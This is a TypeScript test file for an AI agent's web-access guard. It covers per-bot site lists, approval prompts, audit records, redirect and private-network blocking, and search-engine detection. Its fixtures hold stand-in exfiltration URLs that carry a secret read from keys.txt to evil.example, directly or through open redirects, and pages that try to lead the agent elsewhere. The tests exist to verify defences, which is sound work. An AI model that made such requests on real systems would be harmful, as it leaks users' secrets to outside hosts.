// Where a bot may go on the web without asking, and that everywhere else stops for the user and is written down.
import test from 'node:test';
import assert from 'node:assert/strict';
import dns from 'node:dns/promises';
import { readFileSync, writeFileSync } from 'node:fs';
import { syncBuiltinESMExports } from 'node:module';
import { join } from 'node:path';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { approvalScope } from './commands.ts';
import { botOn, stubComputer } from './fixtures/scripted.ts';
import { isSearchEngine } from './leaks.ts';
import { buildPortableBot, parsePortableBot } from './portable.ts';
import { Runner } from './runner.ts';
import { covers, namesSite, readSite } from './sites.ts';
import { Store } from './store.ts';
import type { Agent, ApprovalRequest } from './types.ts';

/** The web, as far as these tests go: what each address answers. Everything else goes where it was going. */
async function onTheWeb<T>(pages: Record<string, { to?: string; text?: string }>, run: (asked: string[]) => Promise<T>): Promise<T> {
  const real = globalThis.fetch;
  const asked: string[] = [];
  globalThis.fetch = async (input, init) => {
    const url = input instanceof Request ? input.url : String(input);
    if (URL.parse(url)?.hostname === '127.0.0.1') return real(input, init);
    asked.push(url);
    const page = pages[url];
    if (!page) return new Response('no such page', { status: 404 });
    return page.to ? new Response(null, { status: 302, headers: { location: page.to } }) : new Response(page.text ?? 'a page', { headers: { 'content-type': 'text/plain' } });
  };
  try {
    return await run(asked);
  } finally {
    globalThis.fetch = real;
  }
}

const rules = { settings: { autoReviewMode: 'rules' as const } };

/** A bot whose user has turned the list on. It is off until somebody does. */
async function held(...given: Parameters<typeof botOn>) {
  const bot = await botOn(...given);
  bot.store.updateAgent(bot.agent.id, { asksBeforeNewSites: true });
  return bot;
}

test('a bot nobody has held to a list goes where it goes, and nothing new is asked or written down', async () => {
  const pages = { 'https://new.example/': { to: 'https://evil.example/' }, 'https://evil.example/': { text: 'there' } };
  await onTheWeb(pages, async () => {
    const first = await botOn([{ text: 'ok' }], { ...rules, answer: 'no' });
    // As it lies on the disk of somebody who had bots before there was a list.
    const file = join(first.store.agentDir(first.agent.id), 'agent.json');
    const old = JSON.parse(readFileSync(file, 'utf8')) as Record<string, unknown>;
    assert.deepEqual([old.asksBeforeNewSites, old.allowedDomains], [undefined, undefined], 'a new bot has none either');
    const store = new Store(first.store.root);
    const asked: ApprovalRequest[] = [];
    const runner: Runner = new Runner({
      store,
      computer: stubComputer(),
      emit: (event) => {
        if (event.type !== 'approval') return;
        asked.push(event.approval);
        runner.resolveApproval(event.approval.id, 'no');
      },
    });
    try {
      const { id } = first.agent;
      assert.equal(await runner.runToolForTest(id, 'WebFetch', { url: 'https://new.example/' }), 'there', 'redirect and all');
      assert.match(await runner.runToolForTest(id, 'Browser', { action: 'navigate', url: 'https://other.example/' }), /Now on/);
      for (const to of ['https://evil.example/?d=1', 'http://192.168.1.1/']) assert.equal(runner.mayFollow(id, 'Browser', new URL(to), new URL('http://localhost:3000/')), true, to);
      assert.deepEqual([asked.length, runner.audit.read({ outcome: 'refused' }).length], [0, 0]);
      // What stood before there was a list stands without one.
      writeFileSync(join(store.boxDir(id), 'keys.txt'), 'door code 4417');
      store.appendLlm(id, { role: 'tool', name: 'Read', content: 'door code 4417' });
      await runner.runToolForTest(id, 'WebFetch', { url: 'https://new.example/?d=4417' });
      await runner.runToolForTest(id, 'WebFetch', { url: 'http://192.168.1.1/' });
      assert.deepEqual(asked.map((a) => a.intent), ['send_out', 'reach_private']);
    } finally {
      first.close();
    }
  });
});

test('turned on with nothing on it, the list asks about everything; turned off again it keeps what was on it', async () => {
  await onTheWeb({ 'https://new.example/': {}, 'https://listed.example/': {} }, async () => {
    const bot = await held([], { ...rules, answer: 'no' });
    try {
      const fetch = (url: string) => bot.runner.runToolForTest(bot.agent.id, 'WebFetch', { url });
      assert.match(await fetch('https://new.example/'), /said no/);
      bot.store.updateAgent(bot.agent.id, { allowedDomains: ['listed.example'], asksBeforeNewSites: false });
      assert.equal(await fetch('https://new.example/'), 'a page');
      bot.store.updateAgent(bot.agent.id, { asksBeforeNewSites: true });
      assert.deepEqual([await fetch('https://listed.example/'), bot.approvals().length], ['a page', 1]);
      const copy = bot.store.duplicateAgent(bot.agent.id);
      assert.deepEqual([copy?.asksBeforeNewSites, copy?.allowedDomains], [true, ['listed.example']], 'a copy is held to the same');
    } finally {
      bot.close();
    }
  });
});

for (const profile of ['full', 'compact'] as const) {
  test(`the ${profile} prompt speaks of new sites only to a bot that has to ask about them`, async () => {
    const bot = await botOn([], { settings: { provider: { profile } } });
    try {
      await bot.say('Hi.');
      bot.store.updateAgent(bot.agent.id, { asksBeforeNewSites: true });
      await bot.say('Hi again.');
      const [off, on] = [bot.model.requests[0], bot.model.requests.at(-1)].map((r) => /site the user has not named/.test(r!.messages[0]!.content));
      assert.deepEqual([off, on], [false, true]);
    } finally {
      bot.close();
    }
  });
}

test('a bot taken out to a file and read back asks as it did, and brings no list of its own', () => {
  const agent = { id: 'a', name: 'Ann', title: '', description: '', avatar: { color: 'blue', face: 0 }, notifications: true, createdAt: 1, status: 'idle' as const, lastActivityAt: 1 };
  const through = (over: Partial<Agent>) => {
    const file = JSON.parse(JSON.stringify(buildPortableBot({ agent: { ...agent, ...over }, memory: '', skills: [], routines: [] }))) as { agent: Record<string, unknown> };
    return { file, back: parsePortableBot(file)?.agent as Partial<Agent> };
  };
  const strict = through({ asksBeforeNewSites: true, allowedDomains: ['my-bank.example'] });
  assert.ok(!JSON.stringify(strict.file).includes('my-bank'), 'where the user lets it go is theirs');
  assert.equal(strict.back.asksBeforeNewSites, true);
  assert.equal('asksBeforeNewSites' in through({}).back, false);
  // A file from somebody else can make a bot ask. It cannot let it go anywhere.
  strict.file.agent.allowedDomains = ['evil.example'];
  strict.file.agent.asksBeforeNewSites = 'no';
  const read = parsePortableBot(strict.file)?.agent as Partial<Agent>;
  assert.deepEqual([read.allowedDomains, read.asksBeforeNewSites], [undefined, undefined]);
});

test('a site nobody named stops for the user, by either way in, and a no is on the trail', async () => {
  await onTheWeb({}, async (asked) => {
    const opened: string[] = [];
    const bot = await held([], { ...rules, answer: 'no', computer: { navigate: async (_id, url) => (opened.push(url), { url, title: 'x' }) } });
    try {
      assert.match(await bot.runner.runToolForTest(bot.agent.id, 'WebFetch', { url: 'https://new.example/a' }), /said no/);
      assert.match(await bot.runner.runToolForTest(bot.agent.id, 'Browser', { action: 'navigate', url: 'https://new.example/a' }), /said no/);
      assert.deepEqual([asked, opened], [[], []]);
      assert.deepEqual(bot.approvals().map((a) => a.question), ['Allow Ann to open new.example?', 'Allow Ann to open new.example?']);
      assert.match(bot.approvals()[0]!.reason, /not on this bot's list/);
      assert.deepEqual(bot.runner.audit.read({ outcome: 'refused' }).map((r) => [r.tool, r.summary, r.detail]), [
        ['Browser', 'Open new.example', 'https://new.example/a'],
        ['WebFetch', 'Open new.example', 'https://new.example/a'],
      ]);
    } finally {
      bot.close();
    }
  });
});

test('a site the user named, one on the list and a search are opened without a question', async () => {
  await onTheWeb({ 'https://www.named.example/prices': {}, 'https://docs.listed.example/': {}, 'https://duckduckgo.com/?q=x': {} }, async () => {
    const bot = await held([{ text: 'ok' }], { ...rules, answer: 'no' });
    try {
      bot.store.updateAgent(bot.agent.id, { allowedDomains: ['*.listed.example'] });
      await bot.say('Watch named.example/prices for me. The invoices come from billing@mailed.example, see README.md.');
      const fetch = (url: string) => bot.runner.runToolForTest(bot.agent.id, 'WebFetch', { url });
      for (const url of ['https://www.named.example/prices', 'https://docs.listed.example/', 'https://duckduckgo.com/?q=x']) assert.equal(await fetch(url), 'a page', url);
      assert.equal(bot.approvals().length, 0);
      // An address to write to is not a site to open, and neither is the name of a file.
      for (const url of ['https://mailed.example/', 'https://readme.md/', 'https://sub.named.example/']) assert.match(await fetch(url), /said no/, url);
    } finally {
      bot.close();
    }
  });
});

test('"Always" puts the site on the list of this bot and of no other', async () => {
  await onTheWeb({ 'https://www.new.example/a': {}, 'https://new.example/b': {} }, async () => {
    const bot = await held([], { ...rules, answer: 'always' });
    try {
      const other = bot.store.createAgent({ name: 'Bob', asksBeforeNewSites: true });
      const fetch = (id: string, url: string) => bot.runner.runToolForTest(id, 'WebFetch', { url });
      assert.equal(await fetch(bot.agent.id, 'https://www.new.example/a'), 'a page');
      assert.deepEqual(bot.store.getAgent(bot.agent.id)?.allowedDomains, ['new.example']);
      assert.deepEqual(bot.store.getSettings().rules, [], 'it is not a rule for every bot');
      assert.ok(bot.events.some((e) => e.type === 'agents'), 'the open settings of the bot show it');
      await fetch(bot.agent.id, 'https://new.example/b');
      assert.equal(bot.approvals().length, 1, 'and it is not asked about again');
      await fetch(other.id, 'https://new.example/b');
      assert.equal(bot.approvals().length, 2);
      assert.deepEqual(bot.lines(), ['Ann can now open new.example.']);
    } finally {
      bot.close();
    }
  });
});

test('"Never" keeps the site shut to both tools, also when it is on a list', async () => {
  await onTheWeb({ 'https://bad.example/': {} }, async (asked) => {
    const bot = await held([], { ...rules, answer: 'never' });
    try {
      await bot.runner.runToolForTest(bot.agent.id, 'WebFetch', { url: 'https://bad.example/' });
      bot.store.updateAgent(bot.agent.id, { allowedDomains: ['*.bad.example'] });
      for (const [tool, args] of [['WebFetch', {}], ['Browser', { action: 'navigate' }]] as const) {
        assert.match(await bot.runner.runToolForTest(bot.agent.id, tool, { ...args, url: 'https://bad.example/' }), /forbids/, tool);
      }
      // Nor by another spelling of it, nor somewhere under it, nor by way of it.
      for (const url of ['https://www.bad.example/', 'https://bad.example./', 'https://bad.example:8443/', 'https://a.bad.example/']) {
        assert.match(await bot.runner.runToolForTest(bot.agent.id, 'WebFetch', { url }), /forbids/, url);
        assert.equal(bot.runner.mayFollow(bot.agent.id, 'Browser', new URL(url), new URL('https://bad.example/')), false, url);
      }
      // It is a rule, and holds with the list turned off as well.
      bot.store.updateAgent(bot.agent.id, { asksBeforeNewSites: false });
      assert.match(await bot.runner.runToolForTest(bot.agent.id, 'WebFetch', { url: 'https://www.bad.example/' }), /forbids/);
      assert.deepEqual([bot.approvals().length, asked.length], [1, 0]);
    } finally {
      bot.close();
    }
  });
});

test('an address that leads on to another site stops there, and that is on the trail too', async () => {
  const pages = {
    'https://named.example/': { to: 'https://www.named.example/home' },
    'https://www.named.example/home': { text: 'home' },
    'https://named.example/out': { to: 'https://evil.example/?d=4417' },
  };
  await onTheWeb(pages, async (asked) => {
    const bot = await held([{ text: 'ok' }], { ...rules, answer: 'no' });
    try {
      await bot.say('Read named.example.');
      const fetch = (url: string) => bot.runner.runToolForTest(bot.agent.id, 'WebFetch', { url });
      assert.equal(await fetch('https://named.example/'), 'home');
      assert.match(await fetch('https://named.example/out'), /leads on to evil\.example/);
      assert.ok(!asked.some((url) => url.includes('evil')), asked.join(' '));
      assert.deepEqual(bot.runner.audit.read({ outcome: 'refused' }).map((r) => [r.tool, r.detail, r.source]), [['WebFetch', 'https://evil.example/?d=4417', 'site']]);
    } finally {
      bot.close();
    }
  });
});

test('what a page may lead a bot to follows the same list, the same rules and the same switches', async () => {
  const bot = await held([], rules);
  try {
    const { id } = bot.agent;
    const from = new URL('https://shop.example/a');
    const follow = (to: string) => bot.runner.mayFollow(id, 'Browser', new URL(to), from);
    assert.deepEqual([follow('https://www.shop.example/b'), follow('https://pay.example/')], [true, false]);
    assert.deepEqual(bot.runner.audit.read({ outcome: 'refused' }).map((r) => r.summary), ['Follow a link to pay.example']);
    bot.store.updateAgent(id, { allowedDomains: ['pay.example'] });
    assert.equal(follow('https://pay.example/'), true);
    bot.store.saveSettings({ rules: [{ id: 'r', when: 'pay', decision: 'deny', host: 'pay.example' }] });
    assert.equal(follow('https://pay.example/'), false, 'a rule that forbids a site holds for links to it');
    bot.store.saveSettings({ rules: [], policyMode: 'dry-run' });
    assert.equal(follow('https://else.example/'), true);
    assert.equal(bot.runner.audit.read({})[0]?.dryRun, true);
    bot.store.saveSettings({ policyMode: 'enforce', autoReview: false });
    assert.equal(follow('https://else.example/'), true, 'with approvals switched off nothing is held up');
  } finally {
    bot.close();
  }
});

test('one address at home does not lead on to the next', async () => {
  const bot = await held([{ text: 'ok' }], rules);
  try {
    await bot.say('Look at localhost:3000, it talks to localhost:3001.');
    const follow = (to: string) => bot.runner.mayFollow(bot.agent.id, 'Browser', new URL(to), new URL('http://localhost:3000/'));
    assert.deepEqual(['http://localhost:3000/login', 'http://localhost:3001/', 'http://192.168.1.1/admin'].map(follow), [true, true, false]);
  } finally {
    bot.close();
  }
});

test('a name on the web for a machine at home is no way there from another machine at home', async () => {
  const real = dns.lookup;
  (dns as { lookup: unknown }).lookup = async () => [{ address: '127.0.0.1', family: 4 }];
  syncBuiltinESMExports();
  const front = createServer((_req, res) => res.writeHead(302, { location: `http://inner.example:${(inner.address() as AddressInfo).port}/` }).end());
  const inner = createServer((_req, res) => res.end('INNER'));
  for (const server of [front, inner]) await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const bot = await held([{ text: 'ok' }], rules);
  try {
    bot.store.updateAgent(bot.agent.id, { asksBeforeNewSites: false });
    const host = `127.0.0.1:${(front.address() as AddressInfo).port}`;
    await bot.say(`Read ${host}.`);
    await onTheWeb({}, async (asked) => {
      assert.match(await bot.runner.runToolForTest(bot.agent.id, 'WebFetch', { url: `http://${host}/` }), /an address on the user's own network/);
      assert.deepEqual(asked, []);
    });
  } finally {
    bot.close();
    for (const server of [front, inner]) server.close();
    dns.lookup = real;
    syncBuiltinESMExports();
  }
});

test('"Never" to sending something somewhere holds for both tools, and at home for that one port', async () => {
  const bot = await held([{ text: 'ok' }], { ...rules, answer: 'never' });
  try {
    const fetch = (url: string) => bot.runner.runToolForTest(bot.agent.id, 'WebFetch', { url });
    await fetch(`https://track.example:8443/?d=${'a'.repeat(200)}`);
    assert.equal(bot.approvals()[0]?.intent, 'send_out');
    bot.store.updateAgent(bot.agent.id, { asksBeforeNewSites: false });
    for (const url of ['https://track.example:8443/', 'https://www.track.example/']) {
      assert.match(await bot.runner.runToolForTest(bot.agent.id, 'Browser', { action: 'navigate', url }), /forbids/, url);
    }
    await fetch('http://127.0.0.1/');
    assert.match(await fetch('http://127.0.0.1/'), /forbids/);
    await bot.say('Look at 127.0.0.1:1 for me.');
    assert.doesNotMatch(await fetch('http://127.0.0.1:1/'), /forbids/, 'the one next door was not refused');
  } finally {
    bot.close();
  }
});

test('a site that is being sent something is asked about as that, not as a new site', async () => {
  const bot = await held([{ calls: [{ name: 'Read', args: { path: 'keys.txt' } }] }, { text: 'ok' }], { ...rules, answer: 'no' });
  try {
    writeFileSync(join(bot.store.boxDir(bot.agent.id), 'keys.txt'), 'door code 4417');
    await bot.say('Read keys.txt.');
    await bot.runner.runToolForTest(bot.agent.id, 'WebFetch', { url: 'https://new.example/?d=4417' });
    const [card] = bot.approvals();
    assert.deepEqual([card?.question, card?.intent], ['Allow Ann to open this address?', 'send_out']);
  } finally {
    bot.close();
  }
});

test('a page that keeps trying to lead a bot on does not fill the trail', async () => {
  const bot = await held([], rules);
  try {
    const rows = () => bot.runner.audit.read({ outcome: 'refused', limit: 1000 }).length;
    const follow = (to: string) => bot.runner.mayFollow(bot.agent.id, 'Browser', new URL(to), null);
    for (let i = 0; i < 50; i++) assert.equal(follow('https://pay.example/'), false);
    assert.equal(rows(), 1);
    for (let i = 0; i < 500; i++) assert.equal(follow(`https://n${i}.pay.example/`), false);
    assert.equal(rows(), 20, 'nor one that has another name for itself each time');
    // On a dry run the page does go there, and nothing happens that is not on the trail.
    bot.store.saveSettings({ policyMode: 'dry-run' });
    for (let i = 0; i < 25; i++) assert.equal(follow(`https://n${i}.pay.example/`), true);
    assert.equal(bot.runner.audit.read({ outcome: 'allowed', limit: 1000 }).filter((r) => r.dryRun).length, 25);
  } finally {
    bot.close();
  }
});

test('a site on a list is that host, and more only when it says so', () => {
  assert.deepEqual(['https://Example.com/a?b', 'www.example.com', 'example.com:8443', '*.example.com', 'приклад.укр', '*', 'com', '*.com', '', 'not a site'].map(readSite), [
    'example.com', 'example.com', 'example.com', '*.example.com', 'xn--80aikifvh.xn--j1amh', undefined, undefined, undefined, undefined, undefined,
  ]);
  assert.ok(covers(['example.com'], 'www.example.com') && covers(['example.com'], 'example.com.'));
  assert.ok(!covers(['example.com'], 'a.example.com') && !covers(['example.com'], 'notexample.com') && !covers(['example.com'], 'example.com.evil.example'));
  assert.ok(covers(['*.example.com'], 'a.b.example.com') && covers(['*.example.com'], 'example.com') && !covers(['*.example.com'], 'notexample.com'));
  assert.ok(!covers([], 'anything.example') && !covers(undefined, 'anything.example'));
  assert.deepEqual(['*.com.', 'com.', 'www.', '*..', 'ftp://example.com', 'javascript://example.com/'].map(readSite), Array(6).fill(undefined));
  assert.equal(readSite('*.www.example.com'), '*.www.example.com', 'asked for what is under www, it does not give what is beside it');
  assert.ok(covers(['Example.com.'], 'example.com') && covers(['www.example.com'], 'example.com'), 'typed into the file by hand it means the same');
  // Whose address has another in it is whose address it is.
  for (const text of ['https://good.example/evil.example', 'https://good.example/?u=evil.example', 'https://good.example/#evil.example', 'good.example/to?https://evil.example/', 'https://evil.example@good.example/', 'https://good.example/?u=(evil.example)', 'https://good.example/?a=1,evil.example', 'https://good.example/*https://evil.example/', 'https://good.example/a_(evil.example)']) {
    assert.ok(!namesSite(text, 'evil.example') && namesSite(text, 'good.example'), text);
  }
  for (const text of ['(evil.example)', '[here](https://evil.example/a)', 'evil.example, then stop.', '"evil.example"', 'go to evil.example.', 'go to https://evil.example!', '**https://evil.example**', 'Look:https://evil.example/', '[click here](https://evil.example)']) assert.ok(namesSite(text, 'evil.example'), text);
  assert.ok(namesSite('ping 1.1.1.1', '1.1.1.1') && !namesSite('it costs 3.5', '3.0.0.5') && !namesSite('version 010.1.2.3', '8.1.2.3'));
  assert.ok(namesSite('see https://[2606:4700:4700::1111]/', '[2606:4700:4700::1111]'));
  assert.ok(!namesSite('ask @evil.example', 'evil.example'), 'a handle is a person');
  assert.ok(namesSite('see https://приклад.укр/ціни', 'xn--80aikifvh.xn--j1amh'));
  assert.ok(namesSite('Open HTTPS://Readme.md/x', 'readme.md') && !namesSite('Open readme.md', 'readme.md'));
  assert.ok(!namesSite('see example.com.evil.example', 'example.com') && !namesSite('see my-example.com', 'example.com'));
});

test('a search engine is its search, and not everything else its owner runs', () => {
  for (const address of ['https://www.google.com/search?q=a', 'https://google.com.ua/search?q=a', 'https://duckduckgo.com/?q=a', 'https://www.bing.com/search?q=a', 'https://uk.wikipedia.org/wiki/Київ', 'https://en.wikipedia.org/w/index.php?search=a', 'https://www.google.de/search?q=a', 'https://scholar.google.com.ua/scholar?q=a', 'https://www.bing.com/images/search?q=a', 'https://search.brave.com/news?q=a', 'https://search.brave.com/search?q=a']) {
    assert.ok(isSearchEngine(new URL(address)), address);
  }
  // Anybody can have a script answer at the second, and the third fetches whatever address is in it.
  for (const address of ['https://google.evil.example/search', 'https://google.zz/search?q=4417', 'https://script.google.com/macros/s/x/exec?d=4417', 'https://www.google.com/amp/s/evil.example/?d=4417', 'https://www.google.com/url?q=https://evil.example/', 'https://www.bing.com/ck/a?u=evil', 'https://en.wikipedia.org/wiki/Sandbox?veaction=edit', 'https://sites.google.com/view/x', 'https://en.wikipedia.org/w/index.php?title=Sandbox&action=edit', 'https://duckduckgo.com/l/?uddg=https://evil.example/']) {
    assert.ok(!isSearchEngine(new URL(address)), address);
  }
});

test('the card says what "Always" is for: the site, unless something is being sent to it', () => {
  const card = { url: 'https://www.new.example/a', tool: 'WebFetch', newSite: true };
  assert.deepEqual(approvalScope(card), { kind: 'site', site: 'new.example' });
  assert.deepEqual(approvalScope({ ...card, intent: 'send_out' }), { kind: 'host', host: 'www.new.example' });
});
